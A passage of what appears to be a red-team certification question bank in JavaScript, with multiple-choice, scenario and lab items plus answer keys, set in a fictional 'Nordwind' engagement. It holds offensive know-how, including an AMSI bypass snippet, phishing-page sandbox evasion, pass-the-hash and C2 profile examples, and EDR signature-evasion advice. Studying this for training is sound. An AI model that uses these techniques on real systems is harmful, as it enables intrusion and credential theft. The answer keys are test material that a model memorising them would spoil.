          "The egress decision is made on destination IP/SNI: your front resolves to shared CDN infrastructure the client already permits, and with SNI and Host matching your own (legitimately provisioned) hostname there is no mismatch to detect. Because the same edge serves the client's real marketing content, wholesale blocking is self-harm. Nothing about this hides traffic from endpoint telemetry — it is purely a network egress play.",
      },
    },
    // ---- Q22 scenario: report-only CA ----
    {
      idx: 22,
      type: "scenario",
      domain: "Cloud & Entra ID",
      points: 20,
      prompt: "HANDS-ON — Find the Conditional Access gap that let a stolen-credential session through.",
      scenario: {
        brief:
          "corp.nordwind.test is Entra-joined with what the identity team describes as 'strict MFA everywhere'. You sprayed and recovered a password for svc-helpdesk, and the sign-in from your VPS succeeded with no MFA prompt. Identify the policy reason.",
        artifacts: [
          {
            name: "Conditional Access policy (export)",
            body:
              "DisplayName   : CA001 — MFA and Compliant Device\n" +
              "State         : Report-only\n" +
              "Include       : All users\n" +
              "Exclude       : none\n" +
              "Conditions    : All platforms · All locations · Client apps: Browser, Mobile apps and desktop clients\n" +
              "Grant controls : Require MFA AND Require device to be marked as compliant",
          },
          {
            name: "Entra sign-in log (excerpt)",
            body:
              "User               : svc-helpdesk@corp.nordwind.test\n" +
              "Client app         : Browser\n" +
              "Device detail      : Unregistered (no device id)\n" +
              "IP                 : 198.51.100.77 (unfamiliar)\n" +
              "Conditional Access : Report-only: MFA required, Compliant device required (would-apply, not enforced)\n" +
              "Result             : Success",
          },
        ],
        task: "Why did the unmanaged-device session succeed despite the policy?",
        format: "Pick one option.",
      },
      options: [
        "svc-helpdesk is in a hidden break-glass exclusion group",
        "The policy is in Report-only mode — Entra evaluates and logs the would-be controls but enforces nothing",
        "Unregistered devices are exempt from Conditional Access by design",
        "Browser client apps are always skipped when 'Mobile apps' is also selected",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "Report-only is the rollout state: the sign-in log even says 'would-apply, not enforced'. Every indicator of a hostile logon is present in the artifact (unregistered device, unfamiliar IP, no MFA), and the policy would have blocked all of it had it been switched on. This is the classic finding for identity teams that never finished their CA rollout, and the remediation is one toggle plus an exclusion strategy.",
      },
    },
    // ---- Q23 phishing sandbox evasion ----
    {
      idx: 23,
      type: "mcq",
      domain: "Phishing Infrastructure",
      points: 10,
      prompt:
        "You review your phishing landing page's JavaScript before wave 2:\n\n`const sandbox = navigator.webdriver || window.outerWidth < 300 || !document.hasFocus(); if (sandbox) { renderNewsletter(); } else { location = credFormUrl; }`\n\nWhat is this logic for?",
      options: [
        "Fingerprinting automated analysis: detonation sandboxes and headless browsers get a harmless newsletter page, while real users on interactive sessions are routed to the credential harvester",
        "Splitting traffic between two phishing kits for A/B testing of pretexts",
        "Complying with ad-network rules that forbid credential pages for bot visitors",
        "Slowing down scrapers so the reverse proxy cache can warm up before launch",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Automated detonation looks nothing like a human: webdriver flags, tiny viewports, unfocused windows. Serving benign content to those signals means URL scanning and gateway sandboxes grade your page as a newsletter, while the first real user clicks through to the AiTM form. It also degrades static analysis of the page, since the credential form only materializes client-side for 'real' visitors.",
      },
    },
    // ---- Q24 pth via cme ----
    {
      idx: 24,
      type: "mcq",
      domain: "Lateral Movement",
      points: 10,
      prompt:
        "From your foothold you run:\n\n`crackmapexec smb 10.20.8.0/24 -u localadmin -H 8AF3D9C44E8B1F8F5C02A1B2C3D4E5F6 --local-auth`\n\n```\nSMB  10.20.8.29  445  APP01  [-] APP01\\localadmin:8af3d9... STATUS_LOGON_FAILURE\nSMB  10.20.8.31  445  APP02  [+] APP02\\localadmin:8af3d9... (Pwn3d!)\n```\n\nWhat happened on APP02?",
      options: [
        "You authenticated as the local administrator using only the NT hash — pass-the-hash over NTLM — and the account has local admin rights there",
        "You cracked localadmin's password with a fast hash mode and logged in with plaintext",
        "You created a new local admin account named localadmin on APP02",
        "You relayed APP01's challenge response to APP02 and captured the session",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Pass-the-hash: the NTLM challenge/response uses the NT hash as the shared secret, so presenting the hash (-H) authenticates as the user without any plaintext. `Pwn3d!` is CME's marker that the credential is in the local administrators group on that host. APP01 simply has a different local admin password — the relay interpretation is a different technique entirely and not what this command does.",
      },
    },
    // ---- Q25 practical: dmz pivot ----
    {
      idx: 25,
      type: "practical",
      domain: "Lateral Movement",
      points: 30,
      prompt: "Practical lab — pivot from a DMZ foothold into the internal segment and prove DC reach.",
      practical: {
        brief:
          "EV-114 initial access succeeded: you have shell on dmz-web01, the Nordwind web tier host in the DMZ. The internal 10.20.0.0/16 segment is reachable only from this host — your ops box cannot route there. Objective: pivot to the internal DC simulation console and capture the proof-of-access marker.",
        task:
          "Enumerate dmz-web01, find the credentials or key material the host uses to reach internal systems, pivot to the internal DC console, and capture the engagement marker.",
        format: "rtd{snake_case_words}",
        env: {
          host: "dmz-web01",
          user: "www-data",
          os: "Ubuntu 22.04 (DMZ web tier)",
          motd: "dmz-web01 — nordwind-app web tier (DMZ). internal 10.20.0.0/16 reachable from here only",
          files: {
            "/home/www-data/README.txt":
              "EV-114 foothold host (nordwind-app RCE, shell as www-data).\n" +
              "Outbound from the ops box to internal nets is blocked at the\n" +
              "DMZ firewall — all internal access must pivot through this host.\n" +
              "Look for how this host legitimately talks to internal systems\n" +
              "(backups, monitoring, deployments) — those creds are your pivot.",
            "/var/www/nordwind-app/config/settings.py":
              "# nordwind-app django settings (production)\n" +
              "DEBUG = False\n" +
              "DATABASES = {\n" +
              "    'default': {\n" +
              "        'ENGINE': 'django.db.backends.mysql',\n" +
              "        'HOST': '10.20.0.55',\n" +
              "        'USER': 'nordwind_app',\n" +
              "        'PASSWORD': '4pp-level-R0only!',\n" +
              "    }\n" +
              "}\n" +
              "# NOTE: app-level DB account, read-only, no shell anywhere",
            "/opt/backup/backup.sh":
              "#!/bin/bash\n" +
              "# nightly dcdump pull: dmz-web01 <- dc01 (internal)\n" +
              "BACKUP_USER=svc_bck\n" +
              "BACKUP_HOST=dc01\n" +
              "export SSHPASS=$(cat /opt/backup/.bkpass)\n" +
              "sshpass -e rsync -a svc_bck@dc01:/srv/dcdump /opt/backup/dcdump/\n" +
              "# ssh key-based access is preferred: /home/www-data/.ssh/id_backup",
            "/home/www-data/.ssh/id_backup":
              "-----BEGIN OPENSSH PRIVATE KEY-----\n" +
              "b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABFwAAAAdzc2gtcn\n" +
              "NhAAAAAwEAAQAAAQEAvNordwindEV114simulatedkeymaterialnotarealkeyx8Q=\n" +
              "-----END OPENSSH PRIVATE KEY-----",
            "/opt/backup/README.md":
              "Backup pipeline (owned by infra team):\n" +
              "  dmz-web01 --(ssh, svc_bck)--> dc01 internal console\n" +
              "The DC simulation console keeps the EV-114 proof-of-access\n" +
              "marker in the svc_bck home directory (.engagement/).",
            "/var/log/nginx/access.log":
              "10.30.0.7 - - [11/Mar/2024:03:12:44] 'GET / HTTP/1.1' 200 812\n" +
              "10.30.0.7 - - [11/Mar/2024:03:12:51] 'GET /assets/app.js HTTP/1.1' 200 40301\n" +
              "203.0.113.44 - - [11/Mar/2024:03:19:02] 'GET /admin HTTP/1.1' 404 -\n" +
              "203.0.113.44 - - [11/Mar/2024:03:19:05] 'GET /.env HTTP/1.1' 404 -",
          },
          systems: [
            {
              host: "dc01",
              user: "svc_bck",
              os: "Windows Server 2022 — DC simulation console",
              motd: "dc01 — CORP.NORDWIND.TEST domain controller (internal, simulation)",
              files: {
                "/home/svc_bck/README.txt":
                  "DC simulation console (svc_bck backup context).\n" +
                  "EV-114 proof of internal-domain access is stored in .engagement/",
                "/home/svc_bck/dcdump-log.txt":
                  "03-11 01:00 systemstate.20140311.exe exported\n" +
                  "03-11 01:12 ntds_export queued (backup context)\n" +
                  "03-11 02:00 rsync session from dmz-web01 completed (svc_bck)",
                "/home/svc_bck/.engagement/proof-of-access.txt":
                  "EV-114 objective: internal DC reached via DMZ pivot.\n" +
                  "proof-of-access marker: rtd{dmz_pivot_dc01_access}",
                "/home/svc_bck/.bash_history":
                  "ls .engagement\n" +
                  "cat .engagement/proof-of-access.txt",
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{dmz_pivot_dc01_access}"],
        explain:
          "The app's DB credentials are a dead end (read-only app account); the real pivot is the backup pipeline — /opt/backup/backup.sh shows dmz-web01 authenticating to dc01 as svc_bck with the SSH key at /home/www-data/.ssh/id_backup. `ssh svc_bck@dc01` lands on the internal DC simulation console, where the proof marker sits in .engagement/proof-of-access.txt: rtd{dmz_pivot_dc01_access}. Pivoting through the host's own legitimate internal trust relationship is the classic DMZ-to-core move.",
      },
    },
    // ---- Q26 scan opsec ----
    {
      idx: 26,
      type: "mcq",
      domain: "Red Team OPSEC",
      points: 10,
      prompt:
        "You need host and service coverage of 10.20.0.0/16 but the SOC correlates scan bursts with Suricata and Zeek. Which approach minimizes your footprint?",
      options: [
        "One aggressive `nmap -sS -p- -T5` across the /16 from the foothold — get it done in an hour",
        "Targeted, slow (T1/T2) scans against only the hosts a given objective requires, spread across time and pivots, using already-collected AD data (DNS, LDAP, Sharphound cache) instead of blind sweeping",
        "ICMP sweep first — echo requests are never logged by Zeek",
        "nmap through proxychains with default timing — the proxy hides the source",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "The OPSEC-correct pattern is 'enumerate from the directory, not the network': LDAP/DNS and cached SharpHound data answer 80% of coverage questions with zero packet noise, and the remainder is slow, targeted, source-diverse scanning. A -T5 full-port sweep is a flare; ICMP is absolutely visible to flow analysis; and a proxy does nothing about rate — the burst is the signal.",
      },
    },
    // ---- Q27 artifact-free execution (multi) ----
    {
      idx: 27,
      type: "multi",
      domain: "Lateral Movement",
      points: 10,
      prompt:
        "With local-admin credentials in hand, which remote-execution approaches create NEITHER a Windows service NOR a scheduled task on the target? (choose 3)",
      options: [
        "PsExec-style execution via service control manager",
        "impacket atexec.py via the task scheduler service",
        "impacket wmiexec.py — Win32_Process::Create over DCOM",
        "WinRM execution (PSRP / winrs) — the WS-Man service host spawns your process",
        "DCOM lateral movement, e.g., MMC20.Application Document.Activate",
      ],
      answer: {
        type: "multi",
        idxs: [2, 3, 4],
        explain:
          "wmiexec (WMI), WinRM (wsmprovhost), and DCOM application abuse all execute inside existing OS facilities — no service install (7045), no task creation (4698), no dropped binary. PsExec installs PSEXESVC and atexec writes a task by design. The trade: WMI/DCOM paths leave RPC and WMI-Activity telemetry instead, so you are choosing which log you appear in, not achieving silence.",
      },
    },
    // ---- Q28 illicit consent grant ----
    {
      idx: 28,
      type: "mcq",
      domain: "Cloud & Entra ID",
      points: 10,
      prompt:
        "A victim follows your link and consents to a multi-tenant Entra ID app YOU registered (requesting delegated Mail.Read, User.Read, openid). What do you gain from that single click?",
      options: [
        "A service principal for your app in the victim tenant holding delegated Mail.Read — you can call Microsoft Graph as that user and read their mailbox, with no password or MFA ever involved",
        "The victim's plaintext password, captured at the consent screen",
        "A Global Administrator role in the victim tenant",
        "Nothing — user consent for Graph scopes always requires an admin",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Illicit consent: the OAuth grant is the credential. Once consented, your app (registered in your own tenant, reachable by anyone) redeems app-level refresh tokens and calls Graph with the delegated scopes — Mail.Read is mailbox read. It fails only where admins disable user consent or scope categories are restricted; default 'allow user consent for verified publisher/all apps' configurations leave the door open.",
      },
    },
    // ---- Q29 scenario: amsi one-liner ----
    {
      idx: 29,
      type: "scenario",
      domain: "Evasion & AV Bypass",
      points: 20,
      prompt: "HANDS-ON — Analyze the bypass snippet pulled from a burned loader.",
      scenario: {
        brief:
          "Your loader was quarantined after wave 1. Reviewing the PowerShell bootstrap that survived, you want to know exactly what it does before redeploying it.",
        artifacts: [
          {
            name: "bootstrap.ps1 (excerpt)",
            body:
              "$a = [Ref].Assembly.GetType('System.Management.Automation.'+'AmsiUtils')\n" +
              "$f = $a.GetField('amsiInit'+'Failed', 'NonPublic,Static')\n" +
              "$f.SetValue($null, $true)",
          },
          {
            name: "operator notes",
            body:
              "Wave 1 telemetry: AMSI content scan fired on the payload body, not on the bootstrap.\n" +
              "Target runs PowerShell 5.1 with transcript logging disabled, ETW providers on.",
          },
        ],
        task: "What does the snippet actually do, and why are the strings split?",
        format: "Pick one option.",
      },
      options: [
        "It sets AmsiUtils.amsiInitFailed to true, so AMSI reports initialization failed and every subsequent scan in the process returns 'not detected'; the string splitting defeats signatures on the literal class and field names",
        "It unloads the AMSI module from the process and detaches all ETW providers in one step",
        "It registers a fake AMSI provider that forwards scan results to the operator's redirector",
        "It elevates the current PowerShell thread token to SYSTEM before the payload runs",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "amsiInitFailed=true tells the .NET AMSI integration that initialization failed, so subsequent content scans (script text, assembly loads) come back clean — the classic AmsiUtils bypass. Splitting 'AmsiUtils' and 'amsiInitFailed' breaks the byte-level signatures that defenders put on those exact literals while .NET happily reassembles them at runtime. It does not touch ETW at all — that requires a separate patch.",
      },
    },
    // ---- Q30 credential guard survival ----
    {
      idx: 30,
      type: "mcq",
      domain: "Persistence & Trust Abuse",
      points: 10,
      prompt:
        "APP03 has Windows Credential Guard enforced and you have code execution as a standard user there. Which attack still works from that host, exactly as it would anywhere else?",
      options: [
        "sekurlsa::logonpasswords dumping plaintext and hashes from LSASS process memory",
        "Kerberoasting — requesting TGS-REPs for SPN accounts over the wire and cracking them offline",
        "WDigest credential extraction of logged-on users' plaintext passwords",
        "Extracting cached interactive-credential material from the Security hive via registry saves",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "Credential Guard virtualizes LSASS so in-memory credential theft (sekurlsa, WDigest plaintext, cached logon material) is blocked on the protected host — but Kerberoasting never touches host-local credential material: you simply request service tickets from the DC over the network like any authenticated client. This is why identity hardening and network-protocol hardening are separate workstreams.",
      },
    },
    // ---- Q31 out-of-scope discovery ----
    {
      idx: 31,
      type: "mcq",
      domain: "Engagement Execution",
      points: 10,
      prompt:
        "While hunting for loot on an in-scope file server, you discover evidence of an unrelated, genuinely malicious third-party compromise: an active cryptominer beaconing to 203.0.113.0/24. Per standard ROE, you should:",
      options: [
        "Document what you observed (without further interacting), notify the client POC through the agreed channel immediately, and let the client decide how to respond",
        "Quietly clean the miner off the host as a courtesy before continuing",
        "Pivot into the mining infrastructure — attacker systems are implicitly fair game",
        "Say nothing until the final report so you don't interrupt your own operations",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "An unrelated active compromise is a client-impact emergency, not red-team loot: the ROE exists precisely for this. You report fast through the defined channel, preserve what you saw, and stop touching it — both to avoid contaminating their IR and to keep your authorization clean. 'Fixing it' yourself, attacking third-party infra, or sitting on it for two weeks all breach the engagement contract.",
      },
    },
    // ---- Q32 malleable profile ----
    {
      idx: 32,
      type: "mcq",
      domain: "C2 Infrastructure",
      points: 10,
      prompt:
        "Your deployed profile contains:\n\n```\nhttp-get {\n    set uri \"/api/v1/telemetry\";\n    client {\n        header \"Accept\" \"application/json\";\n        metadata { base64url; header \"X-Session-Id\"; }\n    }\n    server {\n        header \"Content-Type\" \"application/json\";\n        output { netbios; prepend \"{\\\"events\\\":[\"; append \"]}\"; }\n    }\n}\n```\n\nWhat does this block actually control?",
      options: [
        "The wire shape of the implant's HTTP check-ins and tasking — URI, headers, how metadata is encoded into a header value, and how responses are wrapped to look like a JSON event feed",
        "The implant's compiled language and binary size at build time",
        "The exploit reliability settings for the initial-access stage",
        "The DNS fallback channel used when 443 is unreachable",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "A malleable profile is the traffic grammar: check-in verb/URI, header set, and the transforms (base64url, netbios) that carry metadata and tasking inside otherwise-plausible transactions — here, a telemetry-style JSON API. It changes nothing about how the implant is built or exploited, and it has no DNS role. Detection then has to work on behavior and statistics, not signatures of the transaction shape.",
      },
    },
    // ---- Q33 operator egress discipline ----
    {
      idx: 33,
      type: "mcq",
      domain: "Red Team OPSEC",
      points: 10,
      prompt:
        "Your engagement SOP forbids any direct interaction with client systems from operator laptops — all client-facing traffic must originate from engagement infrastructure. Why?",
      options: [
        "Operator workstations carry your organization's identity (IP ranges, user agents, DNS resolvers, OS fingerprints); one careless direct connection maps the engagement back to your company and burns attribution",
        "The laptops cannot run the attack tooling reliably",
        "It keeps bandwidth costs on the client's links instead of yours",
        "Because only the engagement infrastructure has valid TLS certificates",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Attribution is the asset: your office egress, corporate VPN, DNS habits and tool fingerprints are all long-lived identifiers that connect 'the intruder' to your team. Routing everything through per-engagement infrastructure keeps a clean separation, allows burn-and-rotate, and — equally important — gives the client an unambiguous IOC set that doesn't implicate your organization's routine traffic.",
      },
    },
    // ---- Q34 yara signature avoidance ----
    {
      idx: 34,
      type: "mcq",
      domain: "Evasion & AV Bypass",
      points: 10,
      prompt:
        "The client EDR deploys this rule against in-memory scans:\n\n```\nrule Tool_Loader_Generic {\n    strings:\n        $s1 = \"Invoke-ReflectivePEInjection\" ascii wide\n        $s2 = { 4D 5A 90 00 03 00 00 00 }\n    condition:\n        uint16(0) == 0x5A4D and 2 of ($s1, $s2)\n    }\n```\n\nYour .NET loader currently trips $s1 when it reflects the injection method. Which change removes the signature match without changing behavior?",
      options: [
        "Resolve the method name at runtime (character arithmetic / XOR-built strings) so the literal never exists contiguously in memory, then invoke it via reflection",
        "Recompile the loader as AnyCPU instead of x64",
        "Sign the assembly with a self-generated code-signing certificate",
        "Change the loader's file name and store it in a different directory",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "YARA matches bytes in memory: if the string is never materialized contiguously — built on the stack or decoded at call time — $s1 cannot hit, while the reflective call still resolves the same method. Architecture, signing, and file naming have zero effect on an in-memory string scan (and $s2, the MZ header, only matters inside a mapped PE image, which is the normal reflective-loading case the rule tolerates).",
      },
    },
    // ---- Q35 practical: gpo cpassword ----
    {
      idx: 35,
      type: "practical",
      domain: "Persistence & Trust Abuse",
      points: 30,
      prompt: "Practical lab — decrypt a Group Policy Preferences password from SYSVOL and open the break-glass vault.",
      practical: {
        brief:
          "corp.nordwind.test still ships legacy Group Policy Preferences. You have a read-only SYSVOL mount on your ops box. Somewhere in the policy tree a Preferences XML carries a cpassword blob — and the local admin password it protects also unlocks a root-owned break-glass vault on this host.",
        task:
          "Find the GPP cpassword in SYSVOL, decrypt it, and use the recovered secret to open the break-glass vault (root-owned; you have sudo on this box). Capture the engagement marker.",
        format: "rtd{snake_case_words}",
        env: {
          host: "ops-02",
          user: "op",
          os: "Ubuntu 22.04 (SYSVOL audit box)",
          motd: "EV-114 SYSVOL audit console — /mnt/sysvol (read-only)",
          files: {
            "/home/op/notes/objective.md":
              "GPP audit (EV-114):\n" +
              "1. SYSVOL is mounted read-only at /mnt/sysvol (corp.nordwind.test).\n" +
              "2. Find Groups.xml (Preferences) — look for cpassword blobs.\n" +
              "3. Decrypt: gpp-decrypt <cpassword>\n" +
              "4. The decrypted local-admin secret also unlocks the break-glass\n" +
              "   vault, which lives on the engagement vault host:\n" +
              "     ssh op@vault-01\n" +
              "   The vault file is root-owned there: sudo cat /root/break-glass.txt",
            "/home/op/notes/findings.md":
              "GPP background: cpassword values are AES-256 encrypted with a key\n" +
              "Microsoft published in MS-GPPREF (2.2.1.1.4). gpp-decrypt implements\n" +
              "the algorithm — any domain user who can read SYSVOL can recover the\n" +
              "plaintext. Reported by Microsoft as a critical issue (KB2962486 era).",
            "/home/op/.bash_history":
              "mount | grep sysvol\ngpp-decrypt <cpassword blob from Groups.xml>\nssh op@vault-01\nsudo cat /root/break-glass.txt",
            "/mnt/sysvol/corp.nordwind.test/Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/GPT.INI":
              "[General]\n" +
              "Version=5242943\n" +
              "displayName=Default Domain Policy",
            "/mnt/sysvol/corp.nordwind.test/Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/Machine/Preferences/Groups/Groups.xml":
              `<?xml version="1.0" encoding="utf-8"?>
<Groups clsid="{3125E937-EB16-4b4c-9934-544FC6D24D26}">
  <User clsid="{DF5F1855-51E5-4d24-8B1A-D9BDE98BA1D1}" name="BackupSvc"
        image="2" changed="2024-02-11 10:14:03" uid="{D9B4A7C2-33F1-4E8A-9C21-77B05E1F2C33}">
    <Properties action="U" newName="" fullName="Backup Service"
        description="Local admin via GPP (deprecated - remove)"
        cpassword="AzVJmXh_JAcke0dSKlVTKL0HjnLn0f4M9sXw2u3FqzRbYtGh"
        changeLogon="0" noChange="0" neverExpires="1" acctDisabled="0"
        subAuthority="" userName="BackupSvc"/>
  </User>
</Groups>`,
            "/mnt/sysvol/corp.nordwind.test/Policies/{6AC1786C-016F-11D2-945F-00C04fB984F9}/USER/Preferences/Drives/Drives.xml":
              `<?xml version="1.0" encoding="utf-8"?>
<Drives clsid="{8FDDCC1C-546B-4ed8-B3D1-C1E358B1E314}">
  <Drive clsid="{905D6644-26F5-4b03-8FBA-E878BD47C1D7}" name="Z:"
        image="2" changed="2024-01-30 08:02:11">
    <Properties action="U" thisPath="\\\\dc01\\dcdump$" letter="Z"
        userName="" password="" persistent="0" useLetter="1"/>
  </Drive>
</Drives>`,
          },
          commands: {
            "gpp-decrypt":
              "Password: M@ntenance!2024-GPP\n" +
              "\n" +
              "(decrypted with the public MS-GPPREF AES-256 key — SYSVOL-readable secret recovered)",
            crackmapexec:
              "CME 10.20.0.0/24 -u BackupSvc -p 'M@ntenance!2024-GPP' --local-auth\n" +
              "SMB  10.20.0.15   [+] 10.20.0.15:445  (Pwn3d!)  BackupSvc is local admin\n" +
              "SMB  10.20.0.41   [+] 10.20.0.41:445  (Pwn3d!)  BackupSvc is local admin\n" +
              "SMB  10.20.0.55   [+] 10.20.0.55:445  (Pwn3d!)  BackupSvc is local admin",
          },
          systems: [
            {
              host: "vault-01",
              user: "op",
              os: "Ubuntu 22.04 (engagement vault host)",
              motd: "vault-01 — EV-114 break-glass vault (simulated)",
              files: {
                "/home/op/README.txt":
                  "Engagement vault host (EV-114).\n" +
                  "The break-glass vault is root-owned on this box:\n" +
                  "  sudo cat /root/break-glass.txt\n" +
                  "It opens only with the GPP-derived local admin secret.",
                "/home/op/vault-audit.log":
                  "03-10 18:12 vault integrity check OK\n" +
                  "03-11 09:00 vault integrity check OK\n" +
                  "03-11 14:02 vault integrity check OK",
              },
              commands: {
                "sudo cat /root/break-glass.txt":
                  "BREAK-GLASS VAULT — EV-114\n" +
                  "Unlocked with the GPP-derived local admin secret.\n" +
                  "engagement marker: rtd{gpp_cpassword_breakglass}",
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{gpp_cpassword_breakglass}"],
        explain:
          "The Groups.xml under the Default Domain Policy GUID carries a cpassword; because SYSVOL is world-readable in the domain and the AES key was published in MS-GPPREF, `gpp-decrypt <blob>` yields the local admin password `M@ntenance!2024-GPP`. That secret unlocks the break-glass vault on the engagement vault host (`ssh op@vault-01`, then `sudo cat /root/break-glass.txt` — exactly as the objective notes and history hint), yielding rtd{gpp_cpassword_breakglass}. The Drives.xml map with empty passwords is the usual noise you filter out during GPP audits.",
      },
    },
    // ---- Q36 rbcd ----
    {
      idx: 36,
      type: "mcq",
      domain: "Active Directory Attacks",
      points: 10,
      prompt:
        "You hold GenericWrite over SRV-FILE01's computer object (you can write msDS-AllowedToActOnBehalfOfOtherIdentity), and the domain's MachineAccountQuota is still at its default. What is the correct exploitation path?",
      options: [
        "Reset SRV-FILE01$'s password via its SPN and replay its hash for DCSync",
        "AS-REP roast the SRV-FILE01$ account and crack the machine password",
        "Create a new machine account with PowerMad, write its SID into SRV-FILE01's msDS-AllowedToActOnBehalfOfOtherIdentity, then S4U2Self + S4U2Proxy a service ticket as any user (e.g., a Domain Admin) to SRV-FILE01",
        "Relay the DC's machine-account hash into the attribute and force delegation",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "RBCD: control of the attribute (via GenericWrite) plus the default machine quota (any domain user can add computer accounts) lets you register a fully functional machine account, designate it as allowed to delegate to SRV-FILE01, and then S4U to obtain tickets to that host as any principal. This yields admin on SRV-FILE01, not the domain. Machine accounts require pre-auth (no AS-REP roast), and the attribute write doesn't let you steal SRV-FILE01$'s own key.",
      },
    },
    // ---- Q37 reboot persistence (multi) ----
    {
      idx: 37,
      type: "multi",
      domain: "Persistence & Trust Abuse",
      points: 10,
      prompt:
        "Which persistence primitives survive a reboot using only built-in OS mechanisms — no dropped executable in a startup folder, no new service binary? (choose 3)",
      options: [
        "A WMI permanent event subscription (__EventFilter bound to a CommandLineEventConsumer)",
        "Process hollowing of a long-running service process",
        "A COM hijack redirecting a CLSID's InprocServer32 in HKCU to your DLL",
        "A scheduled task invoking powershell.exe with a hidden window against a remote script",
        "Token duplication of an interactive administrator logon session",
      ],
      answer: {
        type: "multi",
        idxs: [0, 2, 3],
        explain:
          "WMI subscriptions live in the WMI repository, COM hijacks live in the registry, and scheduled tasks live in the task store — all rebuild themselves at boot without a startup-folder or service binary. Process hollowing and token duplication are runtime techniques that vanish on reboot; they are privilege or evasion primitives, not persistence.",
      },
    },
    // ---- Q38 look-alike domain auth ----
    {
      idx: 38,
      type: "mcq",
      domain: "Phishing Infrastructure",
      points: 10,
      prompt:
        "You register nordwind-logistics.info for the campaign. Which email authentication setup maximizes inbox placement for mail sent from that domain?",
      options: [
        "Configure SPF for your sending IPs, sign with DKIM, and publish a DMARC record aligned to the look-alike — authentication passes because you legitimately control the domain you send from",
        "Spoof the From: as billing@corp.nordwind.test — customers always trust the real domain even when SPF fails",
        "Relay through a chain of open proxies to rotate source IPs with no DNS setup",
        "Skip SPF entirely — receivers default to accepting unauthenticated mail from new domains",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Look-alike domains win by being legitimately authenticated: you control the SPF/DKIM/DMARC of your own domain, so alignment passes and reputation accrues to it (which is why aging/warming the domain matters). Spoofing the real domain fails DMARC alignment at any competent receiver, and open relays/unauthenticated sends land in bulk folders or get dropped outright.",
      },
    },
    // ---- Q39 scenario: burned beacon ----
    {
      idx: 39,
      type: "scenario",
      domain: "C2 Infrastructure",
      points: 20,
      prompt: "HANDS-ON — Attribute the burn: match the deployed profile to the SOC's evidence.",
      scenario: {
        brief:
          "Your APP02 beacon was quarantined after two weeks of clean operation. The client's proxy team shared the detection basis. Identify the most plausible trigger.",
        artifacts: [
          {
            name: "deployed malleable profile (excerpt)",
            body:
              "http-get {\n" +
              "    set uri \"/favicon.ico\";\n" +
              "    set verb \"GET\";\n" +
              "    client {\n" +
              "        header \"User-Agent\" \"Mozilla/5.0 (Windows NT 10.0; Win64; x64)\";\n" +
              "        metadata { cookie; }\n" +
              "    }\n" +
              "}",
          },
          {
            name: "proxy log excerpt",
            body:
              "10.20.4.22 - [11/Mar/2024:09:00:12] \"GET /favicon.ico HTTP/1.1\" 200 431\n" +
              "10.20.4.22 - [11/Mar/2024:09:01:12] \"GET /favicon.ico HTTP/1.1\" 200 431\n" +
              "10.20.4.22 - [11/Mar/2024:09:02:12] \"GET /favicon.ico HTTP/1.1\" 200 431\n" +
              "(87 further GETs, identical 60000 ms spacing, identical 431-byte responses)",
          },
        ],
        task: "Which factor most plausibly triggered detection?",
        format: "Pick one option.",
      },
      options: [
        "The User-Agent string is outdated for Windows 10 builds",
        "Perfectly periodic (60.00 s) requests to one static URI with constant-size responses — machine-time behavior that no human client produces",
        "favicon.ico responses should always carry HTTP 304 after the first fetch",
        "The proxy blocks all GET requests originating from server subnets",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "The profile's single static URI plus zero beacon jitter produced a metronome: 90+ GETs at exactly 60000 ms intervals with identical response sizes — a statistical signature no browser or updater exhibits. The UA string is plausible, 304s aren't required, and blanket GET blocking would break the business. Fix: URI rotation, size variance, real jitter, and blending the callback pattern into the host's normal traffic profile.",
      },
    },
    // ---- Q40 useraccountcontrol math ----
    {
      idx: 40,
      type: "mcq",
      domain: "Kerberos Abuse",
      points: 10,
      prompt:
        "Ldapsearch shows a service account with `userAccountControl: 0x400220`. What does that value tell you, offensively?",
      options: [
        "NORMAL_ACCOUNT (0x200) + PASSWD_NOTREQD (0x20) + DONT_REQUIRE_PREAUTH (0x400000) — the account is AS-REP roastable with no pre-authentication required",
        "SERVER_TRUST_ACCOUNT (0x2000) + NOT_DELEGATED (0x100000) — a DC machine account that refuses delegation",
        "SMARTCARD_REQUIRED (0x40000) + DONT_EXPIRE_PASSWD (0x10000) — no interactive logon is possible",
        "TRUSTED_FOR_DELEGATION (0x80000) + ACCOUNTDISABLE (0x2) — unconstrained delegation on a disabled account",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Decompose the mask: 0x400000 is UF_DONT_REQUIRE_PREAUTH, 0x200 is UF_NORMAL_ACCOUNT, 0x20 is UF_PASSWD_NOTREQD. Pre-auth disabled means the KDC hands you an AS-REP encrypted under the user's key without proving identity — GetNPUsers collects it and hashcat -m 18200 cracks it. PASSWD_NOTREQD is the usual companion that also suggests a weak password.",
      },
    },
    // ---- Q41 overpass-the-hash ----
    {
      idx: 41,
      type: "mcq",
      domain: "Kerberos Abuse",
      points: 10,
      prompt:
        "You hold only an NT hash for a domain user, but the next segment enforces Kerberos-only (NTLM is blocked). Which operation converts your position into a usable Kerberos session?",
      options: [
        "Overpass-the-hash — request a TGT using the stolen hash as the key (Rubeus /asktgt /rc4:<nthash> /ptt, or impacket getTGT.py), then use the ticket",
        "Pass-the-ticket with a previously captured TGS for any service",
        "Golden-ticket forgery using the user's hash as the krbtgt key",
        "AS-REP roasting the same account to obtain its password",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
